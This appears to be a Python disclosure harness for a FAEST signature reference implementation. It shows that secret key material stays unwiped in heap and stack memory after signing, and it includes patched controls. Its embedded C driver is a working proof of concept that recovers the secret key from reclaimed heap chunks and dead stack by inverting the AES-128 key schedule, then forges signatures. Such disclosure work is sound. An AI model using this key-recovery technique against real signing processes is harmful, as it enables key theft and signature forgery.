#!/usr/bin/env python3
"""FAEST-10: Reference signing leaves the VOLE mask, AES prover key buffer, and expanded round keys unwiped in heap and stack memory.

Checks:
  1. Pinned SHA-256 hashes across all 12 Reference_Implementation directories
     for faest_impl.c, faest_aes_128.c, faest_aes_192.c, faest_aes_256.c,
     aes.c, bavc.c, and vole.c, and verification of the unwiped free(u)
     (faest_impl.c:456), free(in) (faest_aes_{128,192,256}.c:1257),
     aes_extend_witness_7 stack round_keys (aes.c:877-1005),
     bavc_clear (bavc.c:654-659), and vole.c:291-295 sites.
  2. Live heap-residue witnesses on unmodified Reference_Implementation
     (64-bit Linux glibc >= 2.26 with tcache enabled, submitted Makefile flags
     -O3 -std=gnu11 -march=native -DNDEBUG -DHAVE_OPENSSL) for faest_128s,
     faest_em_128s, faest_128f, and faest_256s:
       - AES prover buffer `in`: immediately after crypto_sign returns and
         the caller zeroes sk, reclaiming heap chunks of `in`'s size recovers
         the raw OWF key (faest_128s, faest_128f, faest_256s) or w XOR
         owf_output (faest_em_128s, yielding w from public pk alone, with no
         signature bytes), verified against public pk and by forging a valid
         fresh-message signature passing crypto_sign_open == 0;
       - VOLE mask `u`: reclaiming heap chunks of `ell_bytes` and XORing with
         public sig.d recovers all surviving tail bytes 16..ell_bytes-1
         (104/104 on faest_128s and faest_128f, 64/64 on faest_em_128s,
         260/260 on faest_256s); on faest_128s and faest_128f, algebraically
         inverting the AES-128 key schedule from witness[16..31]
         (W[4], W[8], W[12], W[16]) recovers the exact OWF secret key and
         forges a fresh-message signature passing crypto_sign_open == 0.
  3. Live pthread dead-stack residue witness on unmodified Reference_Implementation
     (faest_128s and faest_128f):
       - prefilled 0x5A pthread stack has 0 AES-128 round-key hits before
         crypto_sign;
       - after crypto_sign returns on the pthread stack, pthread_join finishes,
         and the caller zeroes sk, scanning the dead stack finds an intact
         expanded AES-128 round key left by aes_extend_witness_7 (aes.c:898),
         algebraically inverts that round key (FIPS 197 §5.2) to the exact
         128-bit OWF secret key verified against public pk (no signature bytes
         needed), and forges a fresh-message signature passing
         crypto_sign_open == 0.
  4. Repaired controls on temporary copies of faest_128s, faest_128f, and
     faest_em_128s adding faest_explicit_bzero before free(u), before free(in),
     and at the end of aes_extend_witness_7 (&round_keys): 0 matches and 0
     recoveries for `in`, `u` (reclaimed tcache head chunks zeroed past glibc
     metadata), and dead-stack round keys while signatures remain valid and
     byte-identical.

Prerequisites:
  64-bit Linux glibc >= 2.26 with tcache enabled (exits 77 / SKIP otherwise,
  including when GLIBC_TUNABLES sets glibc.malloc.tcache_count=0), gcc, and
  OpenSSL libcrypto development headers.
"""

from __future__ import annotations

import argparse
import concurrent.futures
import hashlib
import json
import os
import platform
import re
import shutil
import struct
import subprocess
import tempfile
import time
from pathlib import Path


HERE = Path(__file__).resolve().parent
SUBMISSION = HERE / "submission/nist_submission_round3"
REF_ROOT = SUBMISSION / "Reference_Implementation"
CANDIDATE = "FAEST-10"
JOBS = min(24, os.cpu_count() or 8)
TIMEOUT = 120

SETS = (
    "faest_128s", "faest_128f", "faest_192s", "faest_192f",
    "faest_256s", "faest_256f", "faest_em_128s", "faest_em_128f",
    "faest_em_192s", "faest_em_192f", "faest_em_256s", "faest_em_256f",
)

PINNED_SHA256 = {
    "Reference_Implementation/*/faest_impl.c":
        "90fd42dc5982ebd7107e0c26af6cf8bfe374298c69fc91dc354cfc607717af71",
    "Reference_Implementation/*/faest_aes_128.c":
        "71f7db11bf83dd44d9dac7c445a9a06140895cbc0c455a2946a80e40e57707fe",
    "Reference_Implementation/*/faest_aes_192.c":
        "419bc09f065e8c0098c7581da14b49e24ade7a538b75a49ad07b03f6d1a8efd6",
    "Reference_Implementation/*/faest_aes_256.c":
        "89cb8ec2764c8e8dbecec755f90e8d9dc8a3ace0e1191fa41b9e29f0961ca248",
    "Reference_Implementation/*/aes.c":
        "1022730ced3fcd892eefe9c898108764f2d6f5260a7a326ce0ba3813b8dbb8f4",
    "Reference_Implementation/*/bavc.c":
        "837e6f26675f1c8e32382e49ea68c1bc5ba7111a2276d365d234481c33ab1d83",
    "Reference_Implementation/*/vole.c":
        "06983ecb8f3caafaeb7d3a9ae7a04d6ae3c9230e20a77ce944aa6ebc0b519a49",
}

OPENSSL_PROBE_C = """\
#include <openssl/evp.h>
int main(void) { return EVP_aes_128_ecb() == NULL; }
"""

FREE_U_OLD = """\
    free_pointer_array(&V_row);
    free(u);
    u = NULL;"""

FREE_U_NEW = """\
    free_pointer_array(&V_row);
    faest_explicit_bzero(u, ell_bytes);
    free(u);
    u = NULL;"""

FREE_IN_OLD = """\
  faest_aligned_free(in_tag);
  free(in);"""

FREE_IN_NEW = """\
  faest_aligned_free(in_tag);
  faest_explicit_bzero(in, (beta + FAEST_SSS_R + 2) * blocksize / 8);
  free(in);"""

AES_EXTEND_END_OLD = """\
      // line 25
      add_round_key(round, state, &round_keys, block_words);
    }
    // last round is not commited to, so not computed
  }
}

#if defined(HAVE_OPENSSL)"""

AES_EXTEND_END_NEW = """\
      // line 25
      add_round_key(round, state, &round_keys, block_words);
    }
    // last round is not commited to, so not computed
  }
  faest_explicit_bzero(&round_keys, sizeof(round_keys));
}

#if defined(HAVE_OPENSSL)"""

PATCHED_FILES = {
    "faest_impl.c",
    "faest_aes_128.c",
    "faest_aes_192.c",
    "faest_aes_256.c",
    "aes.c",
}

TEST_TARGETS = {
    "faest_128s": {
        "header": "faest_128s.h",
        "enum": "FAEST_128S",
        "prefix": "faest_128s",
        "is_em": 0,
        "invert_aes128": 1,
        "stack_rk_check": 1,
        "expected_tail": 104,
    },
    "faest_em_128s": {
        "header": "faest_em_128s.h",
        "enum": "FAEST_EM_128S",
        "prefix": "faest_em_128s",
        "is_em": 1,
        "invert_aes128": 0,
        "stack_rk_check": 0,
        "expected_tail": 64,
    },
    "faest_128f": {
        "header": "faest_128f.h",
        "enum": "FAEST_128F",
        "prefix": "faest_128f",
        "is_em": 0,
        "invert_aes128": 1,
        "stack_rk_check": 1,
        "expected_tail": 104,
    },
    "faest_256s": {
        "header": "faest_256s.h",
        "enum": "FAEST_256S",
        "prefix": "faest_256s",
        "is_em": 0,
        "invert_aes128": 0,
        "stack_rk_check": 0,
        "expected_tail": 260,
    },
}

DRIVER_TEMPLATE = r"""
#define _GNU_SOURCE
#include <openssl/evp.h>
#include <pthread.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "aes.h"
#include "api.h"
#include "{header}"
#include "instances.h"
#include "owf.h"

static uint64_t rng_state = UINT64_C(0xFAE5701000000001);
void randombytes(unsigned char* x, unsigned long long xlen) {{
  for (unsigned long long i = 0; i < xlen; i++) {{
    uint64_t z = (rng_state += UINT64_C(0x9E3779B97F4A7C15));
    z = (z ^ (z >> 30)) * UINT64_C(0xBF58476D1CE4E5B9);
    z = (z ^ (z >> 27)) * UINT64_C(0x94D049BB133111EB);
    x[i] = (unsigned char)((z ^ (z >> 31)) & 0xff);
  }}
}}

static const uint8_t SBOX[256] = {{
  0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
  0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,
  0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,
  0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,
  0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,
  0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,
  0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,
  0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,
  0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,
  0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,
  0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,
  0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,
  0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,
  0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,
  0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,
  0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16
}};

static const uint8_t INV_SBOX[256] = {{
  0x52,0x09,0x6a,0xd5,0x30,0x36,0xa5,0x38,0xbf,0x40,0xa3,0x9e,0x81,0xf3,0xd7,0xfb,
  0x7c,0xe3,0x39,0x82,0x9b,0x2f,0xff,0x87,0x34,0x8e,0x43,0x44,0xc4,0xde,0xe9,0xcb,
  0x54,0x7b,0x94,0x32,0xa6,0xc2,0x23,0x3d,0xee,0x4c,0x95,0x0b,0x42,0xfa,0xc3,0x4e,
  0x08,0x2e,0xa1,0x66,0x28,0xd9,0x24,0xb2,0x76,0x5b,0xa2,0x49,0x6d,0x8b,0xd1,0x25,
  0x72,0xf8,0xf6,0x64,0x86,0x68,0x98,0x16,0xd4,0xa4,0x5c,0xcc,0x5d,0x65,0xb6,0x92,
  0x6c,0x70,0x48,0x50,0xfd,0xed,0xb9,0xda,0x5e,0x15,0x46,0x57,0xa7,0x8d,0x9d,0x84,
  0x90,0xd8,0xab,0x00,0x8c,0xbc,0xd3,0x0a,0xf7,0xe4,0x58,0x05,0xb8,0xb3,0x45,0x06,
  0xd0,0x2c,0x1e,0x8f,0xca,0x3f,0x0f,0x02,0xc1,0xaf,0xbd,0x03,0x01,0x13,0x8a,0x6b,
  0x3a,0x91,0x11,0x41,0x4f,0x67,0xdc,0xea,0x97,0xf2,0xcf,0xce,0xf0,0xb4,0xe6,0x73,
  0x96,0xac,0x74,0x22,0xe7,0xad,0x35,0x85,0xe2,0xf9,0x37,0xe8,0x1c,0x75,0xdf,0x6e,
  0x47,0xf1,0x1a,0x71,0x1d,0x29,0xc5,0x89,0x6f,0xb7,0x62,0x0e,0xaa,0x18,0xbe,0x1b,
  0xfc,0x56,0x3e,0x4b,0xc6,0xd2,0x79,0x20,0x9a,0xdb,0xc0,0xfe,0x78,0xcd,0x5a,0xf4,
  0x1f,0xdd,0xa8,0x33,0x88,0x07,0xc7,0x31,0xb1,0x12,0x10,0x59,0x27,0x80,0xec,0x5f,
  0x60,0x51,0x7f,0xa9,0x19,0xb5,0x4a,0x0d,0x2d,0xe5,0x7a,0x9f,0x93,0xc9,0x9c,0xef,
  0xa0,0xe0,0x3b,0x4d,0xae,0x2a,0xf5,0xb0,0xc8,0xeb,0xbb,0x3c,0x83,0x53,0x99,0x61,
  0x17,0x2b,0x04,0x7e,0xba,0x77,0xd6,0x26,0xe1,0x69,0x14,0x63,0x55,0x21,0x0c,0x7d
}};

static const uint8_t AES_RCON[10] = {{
  0x01, 0x02, 0x04, 0x08, 0x10, 0x20, 0x40, 0x80, 0x1b, 0x36
}};

static void aes128_g(uint8_t out[4], const uint8_t in[4], uint8_t rcon) {{
  out[0] = SBOX[in[1]] ^ rcon;
  out[1] = SBOX[in[2]];
  out[2] = SBOX[in[3]];
  out[3] = SBOX[in[0]];
}}

static void aes128_g_inv(uint8_t out[4], const uint8_t in[4], uint8_t rcon) {{
  out[1] = INV_SBOX[in[0] ^ rcon];
  out[2] = INV_SBOX[in[1]];
  out[3] = INV_SBOX[in[2]];
  out[0] = INV_SBOX[in[3]];
}}

/* Algebraically invert any single AES-128 round key `round` (0..10) -> master key (round 0). */
static void invert_aes128_round_key(uint8_t key_out[16], const uint8_t rk[16], int round) {{
  uint8_t cur[16], prev[16];
  memcpy(cur, rk, 16);
  for (int r = round; r >= 1; r--) {{
    uint8_t g[4];
    for (int i = 0; i < 4; i++) {{
      prev[12 + i] = cur[12 + i] ^ cur[8 + i];
      prev[8 + i]  = cur[8 + i]  ^ cur[4 + i];
      prev[4 + i]  = cur[4 + i]  ^ cur[0 + i];
    }}
    aes128_g(g, prev + 12, AES_RCON[r - 1]);
    for (int i = 0; i < 4; i++) {{
      prev[0 + i] = cur[0 + i] ^ g[i];
    }}
    memcpy(cur, prev, 16);
  }}
  memcpy(key_out, cur, 16);
}}

/* Algebraically invert witness[16..31] = (W[4], W[8], W[12], W[16]) -> W[0..3] = owf_key. */
static void invert_aes128_from_w4_w8_w12_w16(uint8_t key_out[16], const uint8_t wit16_31[16]) {{
  const uint8_t* w4  = wit16_31 + 0;
  const uint8_t* w8  = wit16_31 + 4;
  const uint8_t* w12 = wit16_31 + 8;
  const uint8_t* w16 = wit16_31 + 12;

  uint8_t d2[4], d3[4], d4[4], w7[4], w11[4], w15[4], w6[4], w5[4];
  for (int i = 0; i < 4; i++) {{
    d2[i] = w8[i] ^ w4[i];
    d3[i] = w12[i] ^ w8[i];
    d4[i] = w16[i] ^ w12[i];
  }}
  aes128_g_inv(w7,  d2, 0x02);
  aes128_g_inv(w11, d3, 0x04);
  aes128_g_inv(w15, d4, 0x08);

  /* W[15] = W[11] ^ W[10] ^ W[9] ^ W[12] and W[10] ^ W[9] = W[6] */
  for (int i = 0; i < 4; i++) {{
    w6[i] = w15[i] ^ w12[i] ^ w11[i];
    w5[i] = w11[i] ^ w8[i] ^ w7[i] ^ w6[i];
  }}

  /* Invert round 1 -> round 0 */
  uint8_t w0[4], w1[4], w2[4], w3[4], g1w3[4];
  for (int i = 0; i < 4; i++) {{
    w3[i] = w7[i] ^ w6[i];
    w2[i] = w6[i] ^ w5[i];
    w1[i] = w5[i] ^ w4[i];
  }}
  aes128_g(g1w3, w3, 0x01);
  for (int i = 0; i < 4; i++) {{
    w0[i] = w4[i] ^ g1w3[i];
  }}

  memcpy(key_out + 0,  w0, 4);
  memcpy(key_out + 4,  w1, 4);
  memcpy(key_out + 8,  w2, 4);
  memcpy(key_out + 12, w3, 4);
}}

static int range_all_zero(const uint8_t* p, size_t start, size_t end) {{
  for (size_t i = start; i < end; i++) {{
    if (p[i] != 0) return 0;
  }}
  return 1;
}}

/* Dedicated pthread worker for dead-stack aes_extend_witness_7 round-key witness. */
enum {{ STK_SIZE = 1u << 20 }};
static unsigned char g_stk_sk[CRYPTO_SECRETKEYBYTES];
static unsigned char g_stk_sm[32 + CRYPTO_BYTES];
static unsigned long long g_stk_smlen = 0;
static int g_stk_sign_rc = -1;

static void* stack_sign_worker(void* arg) {{
  (void)arg;
  const unsigned char msg[] = "FAEST-10 dead-stack round-key witness";
  g_stk_sign_rc = crypto_sign(g_stk_sm, &g_stk_smlen, msg, 16, g_stk_sk);
  return NULL;
}}

int main(void) {{
  const faest_paramset_t* params = faest_get_paramset({enum_name});
  const size_t ell_bytes = params->ell / 8;
  const size_t lambda_bytes = params->lambda / 8;
  const size_t block_bytes = (32 * params->Nst) / 8;
  const size_t beta = (params->lambda + 32 * params->Nst - 1) / (32 * params->Nst);
  const size_t in_bytes = (beta + params->R + 2) * block_bytes;
  const size_t owf_in_bytes = params->owf_input_size;
  const size_t owf_out_bytes = params->owf_output_size;
  const size_t c_mult_bytes = N_MASK * ((params->n_mult + 7) / 8);
  const size_t d_off = (params->tau - 1) * ell_bytes + c_mult_bytes + 4 * lambda_bytes;
  const int is_em = {is_em};
  const int do_invert = {invert_aes128};
  const int do_stack_rk = {stack_rk_check};

  unsigned char pk[CRYPTO_PUBLICKEYBYTES];
  unsigned char sk[CRYPTO_SECRETKEYBYTES];
  if (crypto_sign_keypair(pk, sk) != 0) return 2;

  /* Snapshot reference values on stack for ground-truth measurement only
   * (recovery itself uses ONLY public pk + public sig.d + reclaimed heap/stack). */
  uint8_t true_key[32];
  memcpy(true_key, sk + owf_in_bytes, lambda_bytes);
  {prefix}_unpacked_private_key_t ref_unpacked;
  if ({prefix}_unpack_private_key(&ref_unpacked, sk) != 0) return 3;
  uint8_t true_witness[512];
  memcpy(true_witness, ref_unpacked.witness, ell_bytes);
  {prefix}_clear_unpacked_private_key(&ref_unpacked);

  /* Keep a copy for the separate pthread dead-stack test, wiped immediately after pthread_join. */
  if (do_stack_rk) {{
    memcpy(g_stk_sk, sk, sizeof(sk));
  }}

  const unsigned char msg1[] = "FAEST-10 reference heap-residue message";
  unsigned char sm1[sizeof(msg1) + CRYPTO_BYTES];
  unsigned long long sm1_len = 0;

  int sign1_rc = crypto_sign(sm1, &sm1_len, msg1, sizeof(msg1) - 1, sk);
  /* Caller explicitly zeroes secret key immediately after signing returns. */
  explicit_bzero(sk, sizeof(sk));

  /* Immediately reclaim freed heap chunks of `in`'s size and `u`'s size BEFORE
   * doing any other heap allocations. */
  enum {{ PROBE_N = 16 }};
  uint8_t* in_chunks[PROBE_N];
  uint8_t* u_chunks[PROBE_N];
  for (int i = 0; i < PROBE_N; i++) {{
    in_chunks[i] = (uint8_t*)malloc(in_bytes);
  }}
  for (int i = 0; i < PROBE_N; i++) {{
    u_chunks[i] = (uint8_t*)malloc(ell_bytes);
  }}

  int in0_tail_zeroed = in_chunks[0] ? range_all_zero(in_chunks[0], 16, in_bytes) : 0;
  int u0_tail_zeroed  = u_chunks[0]  ? range_all_zero(u_chunks[0],  16, ell_bytes) : 0;

  /* 1. Recover OWF secret key from reclaimed `in` chunks using ONLY public pk
   *    (ZERO signature bytes needed!). */
  int in_key_matches = 0;
  int in_recovered = 0;
  int in_exact_match = 0;
  int in_chunk_idx = -1;
  uint8_t sk_from_in[CRYPTO_SECRETKEYBYTES];
  memset(sk_from_in, 0, sizeof(sk_from_in));

  const size_t key_off_in = is_em ? block_bytes : ((beta + 1) * block_bytes);
  for (int i = 0; i < PROBE_N; i++) {{
    if (!in_chunks[i]) continue;
    uint8_t cand_key[32];
    if (is_em) {{
      for (size_t b = 0; b < lambda_bytes; b++) {{
        cand_key[b] = in_chunks[i][key_off_in + b] ^ pk[owf_in_bytes + b];
      }}
    }} else {{
      memcpy(cand_key, in_chunks[i] + key_off_in, lambda_bytes);
    }}
    if (memcmp(cand_key, true_key, lambda_bytes) == 0) in_key_matches++;
    if (!in_recovered) {{
      uint8_t test_out[32];
      {prefix}_owf(cand_key, pk, test_out);
      if (memcmp(test_out, pk + owf_in_bytes, owf_out_bytes) == 0) {{
        in_recovered = 1;
        in_chunk_idx = i;
        in_exact_match = (memcmp(cand_key, true_key, lambda_bytes) == 0);
        memcpy(sk_from_in, pk, owf_in_bytes);
        memcpy(sk_from_in + owf_in_bytes, cand_key, lambda_bytes);
      }}
    }}
  }}

  /* 2. Inspect reclaimed `u` chunks XORed with public sig.d for surviving
   *    tail bytes 16..ell_bytes-1, and (on AES-128 non-EM) invert key schedule. */
  const uint8_t* sig_d = sm1 + (sizeof(msg1) - 1) + d_off;
  size_t best_tail_bytes = 0;
  int u_tail_exact_matches = 0;
  int u_chunk_idx = -1;
  int u_recovered = 0;
  int u_exact_match = 0;
  uint8_t sk_from_u[CRYPTO_SECRETKEYBYTES];
  memset(sk_from_u, 0, sizeof(sk_from_u));

  for (int i = 0; i < PROBE_N; i++) {{
    if (!u_chunks[i]) continue;
    uint8_t cand_wit[512];
    for (size_t b = 16; b < ell_bytes; b++) {{
      cand_wit[b] = u_chunks[i][b] ^ sig_d[b];
    }}
    size_t matched = 0;
    for (size_t b = 16; b < ell_bytes; b++) {{
      if (cand_wit[b] == true_witness[b]) matched++;
    }}
    if (matched == ell_bytes - 16) u_tail_exact_matches++;
    if (matched > best_tail_bytes) {{
      best_tail_bytes = matched;
      u_chunk_idx = i;
    }}
    if (do_invert && !u_recovered) {{
      uint8_t cand_key[16];
      invert_aes128_from_w4_w8_w12_w16(cand_key, cand_wit + 16);
      uint8_t test_out[16];
      {prefix}_owf(cand_key, pk, test_out);
      if (memcmp(test_out, pk + owf_in_bytes, owf_out_bytes) == 0) {{
        u_recovered = 1;
        u_exact_match = (memcmp(cand_key, true_key, 16) == 0);
        memcpy(sk_from_u, pk, owf_in_bytes);
        memcpy(sk_from_u + owf_in_bytes, cand_key, 16);
      }}
    }}
  }}

  for (int i = 0; i < PROBE_N; i++) {{
    free(in_chunks[i]);
    free(u_chunks[i]);
  }}

  /* Verify original signature. */
  unsigned char mout[sizeof(msg1) + CRYPTO_BYTES + 64];
  unsigned long long m1_len = 0;
  int open1_rc = crypto_sign_open(mout, &m1_len, sm1, sm1_len, pk);

  /* Forge fresh messages with recovered heap keys. */
  int in_forge_sign_rc = -1, in_forge_open_rc = -1;
  if (in_recovered) {{
    const unsigned char msg2[] = "FAEST-10 fresh message signed with key recovered from in";
    unsigned char sm2[sizeof(msg2) + CRYPTO_BYTES];
    unsigned long long sm2_len = 0, m2_len = 0;
    in_forge_sign_rc = crypto_sign(sm2, &sm2_len, msg2, sizeof(msg2) - 1, sk_from_in);
    in_forge_open_rc = crypto_sign_open(mout, &m2_len, sm2, sm2_len, pk);
  }}

  int u_forge_sign_rc = -1, u_forge_open_rc = -1;
  if (u_recovered) {{
    const unsigned char msg3[] = "FAEST-10 fresh message signed with key recovered from u";
    unsigned char sm3[sizeof(msg3) + CRYPTO_BYTES];
    unsigned long long sm3_len = 0, m3_len = 0;
    u_forge_sign_rc = crypto_sign(sm3, &sm3_len, msg3, sizeof(msg3) - 1, sk_from_u);
    u_forge_open_rc = crypto_sign_open(mout, &m3_len, sm3, sm3_len, pk);
  }}

  /* 3. Dead-stack AES-128 round-key witness (aes_extend_witness_7 at aes.c:898). */
  int stk_before_hits = 0, stk_after_hits = 0, stk_hit_round = -1;
  size_t stk_hit_from_top = 0;
  int stk_recovered = 0, stk_exact_match = 0;
  int stk_forge_sign_rc = -1, stk_forge_open_rc = -1;
  if (do_stack_rk) {{
    aes_round_keys_t expected_rk;
    aes128_init_round_keys(&expected_rk, true_key);

    uint8_t* stk = (uint8_t*)aligned_alloc(4096, STK_SIZE);
    if (!stk) return 4;
    memset(stk, 0x5A, STK_SIZE);

    for (int r = 0; r <= 10; r++) {{
      for (size_t off = 0; off + 16 <= STK_SIZE; off++) {{
        if (memcmp(stk + off, expected_rk.round_keys[r], 16) == 0) stk_before_hits++;
      }}
    }}

    pthread_attr_t attr;
    pthread_attr_init(&attr);
    pthread_attr_setstack(&attr, stk, STK_SIZE);
    pthread_t thr;
    if (pthread_create(&thr, &attr, stack_sign_worker, NULL) != 0) return 5;
    pthread_join(thr, NULL);
    pthread_attr_destroy(&attr);
    explicit_bzero(g_stk_sk, sizeof(g_stk_sk));

    uint8_t sk_from_stk[CRYPTO_SECRETKEYBYTES];
    memset(sk_from_stk, 0, sizeof(sk_from_stk));
    for (int r = 0; r <= 10; r++) {{
      for (size_t off = 0; off + 16 <= STK_SIZE; off++) {{
        if (memcmp(stk + off, expected_rk.round_keys[r], 16) == 0) {{
          stk_after_hits++;
          if (!stk_recovered) {{
            uint8_t cand_key[16], test_out[16];
            invert_aes128_round_key(cand_key, stk + off, r);
            {prefix}_owf(cand_key, pk, test_out);
            if (memcmp(test_out, pk + owf_in_bytes, owf_out_bytes) == 0) {{
              stk_recovered = 1;
              stk_hit_round = r;
              stk_hit_from_top = STK_SIZE - off;
              stk_exact_match = (memcmp(cand_key, true_key, 16) == 0);
              memcpy(sk_from_stk, pk, owf_in_bytes);
              memcpy(sk_from_stk + owf_in_bytes, cand_key, 16);
            }}
          }}
        }}
      }}
    }}
    explicit_bzero(&expected_rk, sizeof(expected_rk));
    free(stk);

    if (stk_recovered) {{
      const unsigned char msg4[] = "FAEST-10 fresh message signed with key inverted from stack rk";
      unsigned char sm4[sizeof(msg4) + CRYPTO_BYTES];
      unsigned long long sm4_len = 0, m4_len = 0;
      stk_forge_sign_rc = crypto_sign(sm4, &sm4_len, msg4, sizeof(msg4) - 1, sk_from_stk);
      stk_forge_open_rc = crypto_sign_open(mout, &m4_len, sm4, sm4_len, pk);
    }}
  }}

  unsigned char sig_digest[32];
  EVP_Digest(sm1, sm1_len, sig_digest, NULL, EVP_sha256(), NULL);
  printf("sig_sha256=");
  for (int i = 0; i < 32; i++) printf("%02x", sig_digest[i]);
  printf("\n");

  printf("in_bytes=%zu\nell_bytes=%zu\ntail_total=%zu\n", in_bytes, ell_bytes, ell_bytes - 16);
  printf("sign1_rc=%d\nopen1_rc=%d\n", sign1_rc, open1_rc);
  printf("in0_tail_zeroed=%d\nu0_tail_zeroed=%d\n", in0_tail_zeroed, u0_tail_zeroed);
  printf("in_key_matches=%d\nin_recovered=%d\nin_exact_match=%d\nin_chunk_idx=%d\n",
         in_key_matches, in_recovered, in_exact_match, in_chunk_idx);
  printf("in_forge_sign_rc=%d\nin_forge_open_rc=%d\n", in_forge_sign_rc, in_forge_open_rc);
  printf("u_tail_exact_matches=%d\nu_tail_matched=%zu\nu_chunk_idx=%d\n",
         u_tail_exact_matches, best_tail_bytes, u_chunk_idx);
  printf("u_recovered=%d\nu_exact_match=%d\n", u_recovered, u_exact_match);
  printf("u_forge_sign_rc=%d\nu_forge_open_rc=%d\n", u_forge_sign_rc, u_forge_open_rc);
  printf("stk_sign_rc=%d\nstk_before_hits=%d\nstk_after_hits=%d\nstk_hit_round=%d\nstk_hit_from_top=%zu\n",
         g_stk_sign_rc, stk_before_hits, stk_after_hits, stk_hit_round, stk_hit_from_top);
  printf("stk_recovered=%d\nstk_exact_match=%d\nstk_forge_sign_rc=%d\nstk_forge_open_rc=%d\n",
         stk_recovered, stk_exact_match, stk_forge_sign_rc, stk_forge_open_rc);
  return 0;
}}
"""


class Skip(Exception):
    pass


def sha256(path: Path) -> str:
    return hashlib.sha256(path.read_bytes()).hexdigest()


def run(command: list[str], **kwargs) -> subprocess.CompletedProcess[str]:
    return subprocess.run(command, text=True, capture_output=True, **kwargs)


def parse_kv(text: str) -> dict[str, str]:
    out = {}
    for line in text.splitlines():
        if "=" in line:
            k, v = line.split("=", 1)
            out[k.strip()] = v.strip()
    return out


def require_linux_64bit_glibc_tcache() -> str:
    if platform.system() != "Linux":
        raise Skip(
            "64-bit Linux glibc >= 2.26 with tcache enabled is required "
            f"(detected platform {platform.system()!r})"
        )
    if struct.calcsize("P") != 8:
        raise Skip(
            "64-bit Linux glibc >= 2.26 with tcache enabled is required "
            f"(detected {struct.calcsize('P') * 8}-bit pointer width)"
        )
    libc_name, libc_ver = platform.libc_ver()
    if libc_name != "glibc":
        raise Skip(
            "64-bit Linux glibc >= 2.26 with tcache enabled is required "
            f"(detected libc {libc_name!r})"
        )
    m = re.match(r"^(\d+)\.(\d+)", libc_ver)
    ver_tuple = (int(m.group(1)), int(m.group(2))) if m else (0, 0)
    if ver_tuple < (2, 26):
        raise Skip(
            "64-bit Linux glibc >= 2.26 with tcache enabled is required "
            f"(detected glibc {libc_ver!r})"
        )
    if re.search(r"glibc\.malloc\.tcache_count=0(?::|$)", os.environ.get("GLIBC_TUNABLES", "")):
        raise Skip(
            "64-bit Linux glibc >= 2.26 with tcache enabled is required "
            "(GLIBC_TUNABLES disables tcache via glibc.malloc.tcache_count=0)"
        )
    return f"{libc_name} {libc_ver}"


def check_sources() -> tuple[dict[str, bool], dict[str, str]]:
    checks: dict[str, bool] = {}
    hashes: dict[str, str] = {}

    pinned_ok = True
    for pattern, expected in PINNED_SHA256.items():
        prefix, rel = pattern.split("/*/")
        seen = set()
        for s in SETS:
            h_val = sha256(SUBMISSION / prefix / s / rel)
            seen.add(h_val)
            if h_val != expected:
                pinned_ok = False
        hashes[pattern] = next(iter(seen)) if len(seen) == 1 else "MISMATCH"
    checks["pinned_sources_across_12_ref_dirs"] = pinned_ok

    fi = (REF_ROOT / "faest_128s/faest_impl.c").read_text()
    fa128 = (REF_ROOT / "faest_128s/faest_aes_128.c").read_text()
    fa192 = (REF_ROOT / "faest_128s/faest_aes_192.c").read_text()
    fa256 = (REF_ROOT / "faest_128s/faest_aes_256.c").read_text()
    aes_c = (REF_ROOT / "faest_128s/aes.c").read_text()
    aes_lines = aes_c.splitlines()
    bavc = (REF_ROOT / "faest_128s/bavc.c").read_text()
    vole = (REF_ROOT / "faest_128s/vole.c").read_text()

    extend_body = "\n".join(aes_lines[876:1005])
    checks["source_unwiped_free_u_and_in_and_auxiliary_buffers"] = (
        FREE_U_OLD in fi
        and "faest_explicit_bzero" not in fi
        and all(FREE_IN_OLD in txt and "faest_explicit_bzero" not in txt for txt in (fa128, fa192, fa256))
        and "free(com->sd);" in bavc
        and "free(com->k);" in bavc
        and "faest_explicit_bzero" not in bavc
        and "free(ui);" in vole
        and "free(u_hi_all);" in vole
        and "faest_explicit_bzero" not in vole
    )
    checks["source_aes_extend_witness_7_omits_round_keys_wipe"] = (
        aes_lines[876].startswith("void aes_extend_witness_7(")
        and "aes_round_keys_t round_keys;" in aes_lines[897]
        and "faest_explicit_bzero" not in extend_body
        and aes_c.count("faest_explicit_bzero") == 1
        and "faest_explicit_bzero(&ctx->round_keys, sizeof(ctx->round_keys));" in aes_lines[1140]
    )
